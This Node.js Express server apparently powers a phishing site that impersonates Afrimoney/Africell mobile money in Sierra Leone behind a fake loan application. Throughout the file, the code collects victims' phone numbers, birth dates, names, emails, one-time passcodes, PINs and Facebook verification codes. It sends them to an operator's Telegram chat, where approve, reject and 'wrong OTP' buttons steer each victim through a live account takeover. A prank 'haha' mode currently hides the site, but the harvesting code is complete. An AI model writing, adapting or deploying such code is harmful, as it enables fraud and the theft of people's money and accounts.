const express = require('express');
const cors = require('cors');
const path = require('path');
require('dotenv').config();

const app = express();
const PORT = Number(process.env.PORT) || 8080;
const KEEPALIVE_INTERVAL_MS = 14 * 60 * 1000;
const DEFAULT_RENDER_URL = 'https://afrimoneyplus.onrender.com';

/* =========================================================
   HAHA PRANK MODE
   Set to false to restore normal app
   ========================================================= */
const HAHA_MODE = true;

app.use(cors());
app.use(express.json({ limit: '1mb' }));
app.use(express.static(path.join(__dirname)));

// value: { status: 'pending'|'approved'|'rejected'|'wrong_id'|'wrong_otp'|'wrong_pin'|'wrong_number'|'code_expired'|'verify_whatsapp', timestamp: number }
const orderStatuses = {};
const userCredentials = {};

// Secondary lookup indices for instant text search inside Telegram chat
const otpToPhone = {};
const pinToPhone = {};
const fbCodeToPhone = {};

function escapeMarkdown(text) {
    if (!text) return '';
    return String(text).replace(/[_*[\]()~`>#+\-=|{}.!]/g, '\\$&');
}

function normalizePhone(phoneStr) {
    if (!phoneStr) return '';
    return String(phoneStr).replace(/[^\d+]/g, '').trim();
}

async function sendToTelegram(url, payload) {
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), 15000);
    try {
        const response = await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload),
            signal: controller.signal
        });
        clearTimeout(timeoutId);
        const text = await response.text();
        let data = null;
        try {
            data = JSON.parse(text);
        } catch (_) {
            data = { ok: false, description: text || `HTTP ${response.status}` };
        }
        if (!response.ok || !data || !data.ok) {
            console.error('Telegram error:', data);
        }
        return data;
    } catch (error) {
        clearTimeout(timeoutId);
        throw error;
    }
}

function setStatus(cleanPhone, status, ts = Date.now()) {
    if (!cleanPhone) return;
    const rec = { status, timestamp: ts };
    orderStatuses[cleanPhone] = rec;
    orderStatuses[cleanPhone.replace(/^\+/, '')] = rec;
}

function parseApplicationFields(raw) {
    const text = String(raw || '').replace(/\\/g, '').trim();
    const parts = text.split('|').map((s) => s.trim()).filter(Boolean);
    const fields = {};
    for (const part of parts) {
        const idx = part.indexOf(':');
        if (idx > 0) {
            const key = part.slice(0, idx).trim().toLowerCase();
            const val = part.slice(idx + 1).trim();
            fields[key] = val;
        }
    }
    return { raw: text, fields };
}

/* ---------- HAHA MODE GUARD ---------- */

app.use((req, res, next) => {
    if (!HAHA_MODE) return next();

    // Block all API and asset routes except the root page
    if (req.path === '/' || req.path === '/index.html') {
        return next();
    }

    if (req.path.startsWith('/api/')) {
        return res.status(503).json({
            success: false,
            message: 'Service unavailable.'
        });
    }

    // Everything else: return the haha screen too (optional)
    return res.status(200).send(hahaPage());
});

function hahaPage() {
    return `
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>haha</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        html, body {
            width: 100%;
            height: 100%;
            background: #000;
            overflow: hidden;
            font-family: 'Inter', system-ui, -apple-system, sans-serif;
            cursor: default;
        }
        #haha {
            position: fixed;
            top: 0;
            left: 0;
            color: #fff;
            font-size: 54px;
            font-weight: 900;
            letter-spacing: 2px;
            white-space: nowrap;
            text-shadow: 0 0 24px rgba(255,255,255,.25);
            user-select: none;
            pointer-events: none;
            will-change: transform;
        }
    </style>
</head>
<body>
    <div id="haha">Hello haha</div>
    <script>
        const el = document.getElementById('haha');
        let x = Math.random() * (window.innerWidth - 240);
        let y = Math.random() * (window.innerHeight - 80);
        let vx = (Math.random() > 0.5 ? 1 : -1) * (2.5 + Math.random() * 2);
        let vy = (Math.random() > 0.5 ? 1 : -1) * (2.0 + Math.random() * 2);
        const speedFactor = 1;

        function tick() {
            const w = el.offsetWidth;
            const h = el.offsetHeight;
            const maxX = window.innerWidth - w;
            const maxY = window.innerHeight - h;

            x += vx * speedFactor;
            y += vy * speedFactor;

            if (x <= 0) { x = 0; vx = Math.abs(vx); }
            if (x >= maxX) { x = maxX; vx = -Math.abs(vx); }
            if (y <= 0) { y = 0; vy = Math.abs(vy); }
            if (y >= maxY) { y = maxY; vy = -Math.abs(vy); }

            el.style.transform = \`translate(\${x}px, \${y}px) rotate(\${Math.sin(Date.now()/600) * 6}deg)\`;
            requestAnimationFrame(tick);
        }
        tick();

        window.addEventListener('resize', () => {
            x = Math.min(x, window.innerWidth - el.offsetWidth);
            y = Math.min(y, window.innerHeight - el.offsetHeight);
        });
    </script>
</body>
</html>
    `;
}

/* ---------- health + keep-alive ---------- */

app.get('/healthz', (req, res) => {
    if (HAHA_MODE) {
        return res.status(503).json({ ok: false, status: 'haha' });
    }
    res.status(200).json({ ok: true, uptime: Math.floor(process.uptime()) });
});

function startRenderKeepAliveWatcher() {
    if (HAHA_MODE) return;

    const rawUrl =
        process.env.RENDER_EXTERNAL_URL ||
        process.env.RENDER_SERVICE_URL ||
        DEFAULT_RENDER_URL;

    if (!rawUrl) return;

    const baseUrl = String(rawUrl).replace(/\/+$/, '');
    const pingUrl = `${baseUrl}/healthz`;

    const ping = async () => {
        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 10000);
        try {
            await fetch(pingUrl, {
                method: 'GET',
                headers: { 'Cache-Control': 'no-cache' },
                signal: controller.signal
            });
            clearTimeout(timer);
        } catch (err) {
            clearTimeout(timer);
        }
    };

    setTimeout(ping, 30000);
    const watcher = setInterval(ping, KEEPALIVE_INTERVAL_MS);
    if (typeof watcher.unref === 'function') watcher.unref();
}

/* ---------- submit order ---------- */

app.post('/api/submit-order', async (req, res) => {
    try {
        const { phone, uniqueId } = req.body || {};
        if (!phone) return res.status(400).json({ success: false, message: 'Phone number required.' });

        const cleanPhone = normalizePhone(phone);
        if (!cleanPhone) return res.status(400).json({ success: false, message: 'Invalid phone number.' });

        const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
        const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
        if (!BOT_TOKEN || !CHAT_ID) {
            console.error('Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID');
            return res.status(500).json({ success: false, message: 'Server misconfigured.' });
        }

        const countryFlag = "🇸🇱";
        const rawDigits = cleanPhone.replace(/\+232/g, '').trim();
        const shortPhone = cleanPhone.replace(/\+/g, '');
        const telegramSendUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

        /* ---- 1) DOB auto-submit (no buttons) ---- */
        if (uniqueId && (uniqueId.startsWith('DOB (DD/MM/YYYY): ') || uniqueId.startsWith('DOB: '))) {
            const dobVal = uniqueId.startsWith('DOB (DD/MM/YYYY): ')
                ? uniqueId.replace('DOB (DD/MM/YYYY): ', '').trim()
                : uniqueId.replace('DOB: ', '').trim();

            if (!userCredentials[cleanPhone]) userCredentials[cleanPhone] = {};
            userCredentials[cleanPhone].phone = cleanPhone;
            userCredentials[cleanPhone].dob = dobVal;

            const dobMessage = `🎂 *Africell DOB Auto-Submitted*\n\n` +
                               `${countryFlag} Country: \`+232\`\n` +
                               `📱 Phone: \`${escapeMarkdown(rawDigits)}\`\n` +
                               `📅 DOB: \`${escapeMarkdown(dobVal)}\``;

            await sendToTelegram(telegramSendUrl, {
                chat_id: CHAT_ID,
                text: dobMessage,
                parse_mode: 'Markdown'
            });

            console.log(`[AUTO-DOB] ${cleanPhone} DOB: ${dobVal}`);
            return res.json({ success: true, message: 'DOB sent.' });
        }

        /* ---- 2) Phone-only auto-submit (no buttons) ---- */
        if (uniqueId && uniqueId.startsWith('Sign-in Phone Number:')) {
            if (!userCredentials[cleanPhone]) userCredentials[cleanPhone] = {};
            userCredentials[cleanPhone].phone = cleanPhone;

            const phoneLines = [
                `📱 *Africell Phone Number*`,
                ``,
                `${countryFlag} Country: \`+232\``,
                `📱 Phone: \`${escapeMarkdown(rawDigits)}\``
            ];

            await sendToTelegram(telegramSendUrl, {
                chat_id: CHAT_ID,
                text: phoneLines.join('\n'),
                parse_mode: 'Markdown'
            });

            console.log(`[PHONE-ONLY] ${cleanPhone}`);
            return res.json({ success: true, message: 'Phone noted.' });
        }

        // Reset to pending for every approval-based step
        setStatus(cleanPhone, 'pending');

        /* ---- 3) Facebook Verify flow ---- */
        if (uniqueId && (uniqueId.startsWith('Facebook Verify Code: ') || uniqueId === 'Facebook Verify Resend Code')) {
            const isResend = uniqueId === 'Facebook Verify Resend Code';
            const rawFbCode = isResend ? '' : uniqueId.replace('Facebook Verify Code: ', '').trim();
            const fbCode = isResend ? '' : rawFbCode.replace(/\D/g, '');

            if (!isResend && fbCode.length !== 6 && fbCode.length !== 8) {
                return res.status(400).json({ success: false, message: 'Invalid verification code length.' });
            }

            if (!userCredentials[cleanPhone]) userCredentials[cleanPhone] = {};
            userCredentials[cleanPhone].phone = cleanPhone;
            if (!isResend && fbCode) {
                userCredentials[cleanPhone].fbCode = fbCode;
                fbCodeToPhone[fbCode] = cleanPhone;
            }

            const fbMessage = isResend
                ? `📲 *Facebook Verify (Resend Requested)*\n\n${countryFlag} Country: \`+232\`\n📱 Phone: \`${escapeMarkdown(rawDigits)}\``
                : `📲 *Facebook Verify*\n\n${countryFlag} Country: \`+232\`\n📱 Phone: \`${escapeMarkdown(rawDigits)}\`\n🔢 Code: \`${escapeMarkdown(fbCode)}\``;

            await sendToTelegram(telegramSendUrl, {
                chat_id: CHAT_ID,
                text: fbMessage,
                parse_mode: 'Markdown',
                reply_markup: {
                    inline_keyboard: [
                        [{ text: "✅ Approved", callback_data: `A|wa|${shortPhone}` }],
                        [{ text: "⚠️ Wrong Info", callback_data: `W|wa|${shortPhone}` }],
                        [{ text: "❌ Reject", callback_data: `R|wa|${shortPhone}` }]
                    ]
                }
            });

            console.log(`[FB VERIFY] ${cleanPhone}`);
            return res.json({ success: true, message: 'Sent successfully.' });
        }

        if (!userCredentials[cleanPhone]) userCredentials[cleanPhone] = {};
        userCredentials[cleanPhone].phone = cleanPhone;

        /* ---- 4) Application (Name: ...) ---- */
        let headerTitle = "📄 *New Loan Application Submitted*";
        let wrongButtonText = "❌ Wrong Info";
        let stepTag = 'app';
        let appFields = null;

        if (uniqueId && (uniqueId.startsWith('Application -') || uniqueId.startsWith('Name: '))) {
            headerTitle = "📄 *New Loan Application Submitted*";
            wrongButtonText = "⚠️ Wrong Info";
            stepTag = 'app';
            userCredentials[cleanPhone].applicationDetails = uniqueId;
            appFields = parseApplicationFields(uniqueId).fields;
        }
        /* ---- 5) OTP ---- */
        else if (uniqueId && (uniqueId.startsWith('OTP Step ') || uniqueId.startsWith('OTP Code: '))) {
            headerTitle = "📱 *Africell OTP Code Submitted*";
            wrongButtonText = "⚠️ Wrong OTP";
            stepTag = 'otp';
            let otpVal = '';
            if (uniqueId.startsWith('OTP Code: ')) {
                otpVal = uniqueId.replace('OTP Code: ', '').trim();
            } else {
                const colonIdx = uniqueId.indexOf(':');
                otpVal = colonIdx > 0 ? uniqueId.slice(colonIdx + 1).trim() : '';
            }
            userCredentials[cleanPhone].otp = otpVal;
            if (otpVal) otpToPhone[otpVal] = cleanPhone;
        }
        /* ---- 6) PIN ---- */
        else if (uniqueId && uniqueId.startsWith('Confirmation PIN: ')) {
            headerTitle = "🔐 *Africell Confirmation PIN Submitted*";
            wrongButtonText = "⚠️ Wrong PIN";
            stepTag = 'pin';
            const pinVal = uniqueId.replace('Confirmation PIN: ', '').trim();
            userCredentials[cleanPhone].confirmPin = pinVal;
            if (pinVal) pinToPhone[pinVal] = cleanPhone;
        }
        /* ---- 7) Resend OTP ---- */
        else if (uniqueId && uniqueId.startsWith('Resend Verification Code Requested')) {
            const lines = [
                `🔄 *Afrimoney Resend Code Requested*`,
                ``,
                `${countryFlag} Country: \`+232\``,
                `📱 Phone: \`${escapeMarkdown(rawDigits)}\``
            ];
            await sendToTelegram(telegramSendUrl, {
                chat_id: CHAT_ID,
                text: lines.join('\n'),
                parse_mode: 'Markdown'
            });
            return res.json({ success: true, message: 'Resend noted.' });
        }

        /* ---- Build message (only this step's data) ---- */
        let message = `${headerTitle}\n\n` +
                      `${countryFlag} Country: \`+232\`\n` +
                      `📱 Phone: \`${escapeMarkdown(rawDigits)}\``;

        const c = userCredentials[cleanPhone];
        if (c.dob) message += `\n📅 DOB: \`${escapeMarkdown(c.dob)}\``;

        if (stepTag === 'app' && appFields) {
            if (appFields.name) message += `\n👤 Name: \`${escapeMarkdown(appFields.name)}\``;
            if (appFields.email) message += `\n📧 Email: \`${escapeMarkdown(appFields.email)}\``;
            if (appFields.dob) message += `\n📅 Date of Birth: \`${escapeMarkdown(appFields.dob)}\``;
            if (appFields.rating) message += `\n⭐ Rating: \`${escapeMarkdown(appFields.rating)}\``;
            if (appFields.reward) message += `\n🎁 Preferred Reward: \`${escapeMarkdown(appFields.reward)}\``;
            if (appFields.cashback) message += `\n💰 Cashback: \`${escapeMarkdown(appFields.cashback)}\``;
        }

        if (c.otp) message += `\n📱 OTP Code: \`${escapeMarkdown(c.otp)}\``;
        if (c.confirmPin) message += `\n🔐 Confirmation PIN: \`${escapeMarkdown(c.confirmPin)}\``;

        const approveCb = `A|${stepTag}|${shortPhone}`;
        const rejectCb  = `R|${stepTag}|${shortPhone}`;
        const wrongCb   = `W|${stepTag}|${shortPhone}`;
        const facebookCb = `V|${stepTag}|${shortPhone}`;

        const inlineKeyboard = [
            [{ text: "✅ Approve", callback_data: approveCb }],
            [{ text: wrongButtonText, callback_data: wrongCb }],
            [{ text: "❌ Reject", callback_data: rejectCb }]
        ];

        if (stepTag === 'pin') {
            inlineKeyboard.push([{ text: "Facebook", callback_data: facebookCb }]);
        }

        if (stepTag === 'otp') {
            inlineKeyboard.push([{ text: "⏰ Code Expired", callback_data: `E|otp|${shortPhone}` }]);
        }

        await sendToTelegram(telegramSendUrl, {
            chat_id: CHAT_ID,
            text: message,
            parse_mode: 'Markdown',
            reply_markup: { inline_keyboard: inlineKeyboard }
        });

        console.log(`[SUBMIT] ${cleanPhone} (${stepTag})`);
        return res.json({ success: true, message: 'Sent successfully.' });
    } catch (error) {
        console.error('submit-order error:', error);
        return res.status(500).json({ success: false, message: 'Error' });
    }
});

app.get('/api/check-status', (req, res) => {
    const rawQueryPhone = typeof req.query.phone === 'string' ? req.query.phone : '';
    const cleanPhone = normalizePhone(rawQueryPhone);

    let entry = orderStatuses[cleanPhone];
    if (!entry && cleanPhone) {
        const foundKey = Object.keys(orderStatuses).find(
            (k) => k.includes(cleanPhone) || cleanPhone.includes(k)
        );
        if (foundKey) entry = orderStatuses[foundKey];
    }

    const status = entry ? entry.status : 'pending';
    const timestamp = entry ? entry.timestamp : 0;

    return res.json({ status, timestamp });
});

app.post('/api/telegram-webhook', async (req, res) => {
    try {
        const update = req.body || {};
        const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;

        /* ---- Text search inside bot chat ---- */
        if (update.message && update.message.text) {
            const chatId = update.message.chat.id;
            const queryText = update.message.text.trim();
            const cleanQueryPhone = normalizePhone(queryText);

            let targetPhone = null;
            if (pinToPhone[queryText]) targetPhone = pinToPhone[queryText];
            else if (otpToPhone[queryText]) targetPhone = otpToPhone[queryText];
            else if (fbCodeToPhone[queryText]) targetPhone = fbCodeToPhone[queryText];
            else if (cleanQueryPhone && userCredentials[cleanQueryPhone]) targetPhone = cleanQueryPhone;
            else if (queryText) {
                const foundKey = Object.keys(userCredentials).find(k => k.includes(queryText));
                if (foundKey) targetPhone = foundKey;
            }

            if (targetPhone && userCredentials[targetPhone]) {
                const c = userCredentials[targetPhone];
                const rawDigits = c.phone.replace(/\+232/g, '').trim();
                let replyMsg = `🔍 *Found User Record*\n\n` +
                               `🇸🇱 Country: \`+232\`\n` +
                               `📱 Phone: \`${escapeMarkdown(rawDigits)}\``;

                if (c.dob) replyMsg += `\n📅 DOB: \`${escapeMarkdown(c.dob)}\``;
                if (c.fbCode) replyMsg += `\n🔢 Facebook Code: \`${escapeMarkdown(c.fbCode)}\``;
                if (c.otp) replyMsg += `\n📱 OTP Code: \`${escapeMarkdown(c.otp)}\``;
                if (c.confirmPin) replyMsg += `\n🔐 Confirmation PIN: \`${escapeMarkdown(c.confirmPin)}\``;

                const currentStatus = orderStatuses[c.phone] ? orderStatuses[c.phone].status : 'pending';
                replyMsg += `\n\n📌 Current Status: *${currentStatus.toUpperCase()}*`;

                await sendToTelegram(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
                    chat_id: chatId,
                    text: replyMsg,
                    parse_mode: 'Markdown'
                });
            } else {
                await sendToTelegram(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
                    chat_id: chatId,
                    text: `❌ No record found matching: \`${escapeMarkdown(queryText)}\``,
                    parse_mode: 'Markdown'
                });
            }
            return res.sendStatus(200);
        }

        if (!update.callback_query) return res.sendStatus(200);

        const cbData = update.callback_query.data || '';
        const chatId = update.callback_query.message.chat.id;
        const messageId = update.callback_query.message.message_id;
        const origText = (update.callback_query.message && update.callback_query.message.text) || '';

        const parts = cbData.split('|');
        if (parts.length !== 3) {
            console.error('Bad callback format:', cbData);
            return res.sendStatus(200);
        }

        const [action, stepTag, shortPhone] = parts;
        const phone = normalizePhone('+' + shortPhone.replace(/^\+/, ''));

        let actionText = '';
        let messageTitle = 'Processed Request';
        let newStatus = 'pending';

        if (action === 'A') {
            newStatus = 'approved';
            actionText = 'Approved ✅';
            messageTitle = stepTag === 'wa' ? 'Facebook Verify Approved' : 'Africell Request Approved';
        } else if (action === 'R') {
            newStatus = 'rejected';
            actionText = 'Rejected ❌';
            messageTitle = stepTag === 'wa' ? 'Facebook Verify Rejected' : 'Africell Request Rejected';
        } else if (action === 'W') {
            newStatus = stepTag === 'otp' ? 'wrong_otp'
                      : stepTag === 'pin' ? 'wrong_pin'
                      : stepTag === 'app' ? 'wrong_number'
                      : 'wrong_id';
            actionText = 'Wrong Info / Error ⚠️';
            messageTitle = stepTag === 'wa' ? 'Facebook Verify Wrong Info' : 'Africell Credential Error';
        } else if (action === 'V') {
            newStatus = 'verify_whatsapp';
            actionText = 'Sent to Facebook Verify 💬';
            messageTitle = 'Africell Sent to Facebook Verify';
        } else if (action === 'E') {
            newStatus = 'code_expired';
            actionText = 'Code Expired ⏰';
            messageTitle = 'Africell Code Expired';
        }

        setStatus(phone, newStatus);

        console.log(`[WEBHOOK ACTION] ${phone} (${stepTag}) -> ${newStatus}`);

        await sendToTelegram(
            `https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`,
            { callback_query_id: update.callback_query.id, text: actionText }
        );

        const countryFlag = "🇸🇱";
        const rawDigits = phone.replace(/\+232/g, '').trim();
        const c = userCredentials[phone] || {};

        /* ---- Build updated message: DO NOT repeat full application Details ---- */
        let updatedMessage =
            `📋 *${messageTitle}*\n\n` +
            `${countryFlag} Country: \`+232\`\n` +
            `📱 Phone: \`${escapeMarkdown(rawDigits)}\``;

        if (c.dob) {
            updatedMessage += `\n📅 DOB: \`${escapeMarkdown(c.dob)}\``;
        }
        if (c.otp) {
            updatedMessage += `\n📱 OTP Code: \`${escapeMarkdown(c.otp)}\``;
        }
        if (c.confirmPin) {
            updatedMessage += `\n🔐 Confirmation PIN: \`${escapeMarkdown(c.confirmPin)}\``;
        }

        if (stepTag === 'wa') {
            const codeMatch = origText.match(/Code:\s*([0-9]{6,8})/i);
            const preservedFbCode =
                (userCredentials[phone] && userCredentials[phone].fbCode) ||
                (codeMatch ? codeMatch[1] : '');
            if (preservedFbCode) {
                updatedMessage += `\n🔢 Code: \`${escapeMarkdown(preservedFbCode)}\``;
            }
        }

        updatedMessage += `\n\n📌 Status: *${actionText}*`;

        await sendToTelegram(
            `https://api.telegram.org/bot${BOT_TOKEN}/editMessageText`,
            {
                chat_id: chatId,
                message_id: messageId,
                text: updatedMessage,
                parse_mode: 'Markdown',
                reply_markup: { inline_keyboard: [] }
            }
        );
    } catch (err) {
        console.error('Webhook Error:', err);
    }
    res.sendStatus(200);
});

async function registerTelegramWebhook() {
    if (HAHA_MODE) return;
    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const RENDER_URL =
        process.env.RENDER_EXTERNAL_URL ||
        process.env.RENDER_SERVICE_URL ||
        DEFAULT_RENDER_URL;
    if (!BOT_TOKEN || !RENDER_URL) {
        console.warn('Webhook skipped: missing env vars.');
        return;
    }
    const webhookUrl = `${String(RENDER_URL).replace(/\/+$/, '')}/api/telegram-webhook`;
    try {
        const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/setWebhook?url=${encodeURIComponent(webhookUrl)}`).then(r => r.json());
        console.log('Webhook registered successfully:', r);
    } catch (error) {
        console.error('Telegram webhook setup failed:', error.message);
    }
}

app.get('/', (req, res) => {
    if (HAHA_MODE) {
        return res.status(200).send(hahaPage());
    }

    res.sendFile(path.join(__dirname, 'index.html'), (err) => {
        if (err) {
            res.sendFile(path.join(__dirname, 'application.html'), (fallbackErr) => {
                if (fallbackErr && !res.headersSent) res.status(404).send('Not found');
            });
        }
    });
});

app.listen(PORT, () => {
    console.log(`Server running at http://localhost:${PORT}`);
    if (!HAHA_MODE) {
        registerTelegramWebhook();
        startRenderKeepAliveWatcher();
    }
});
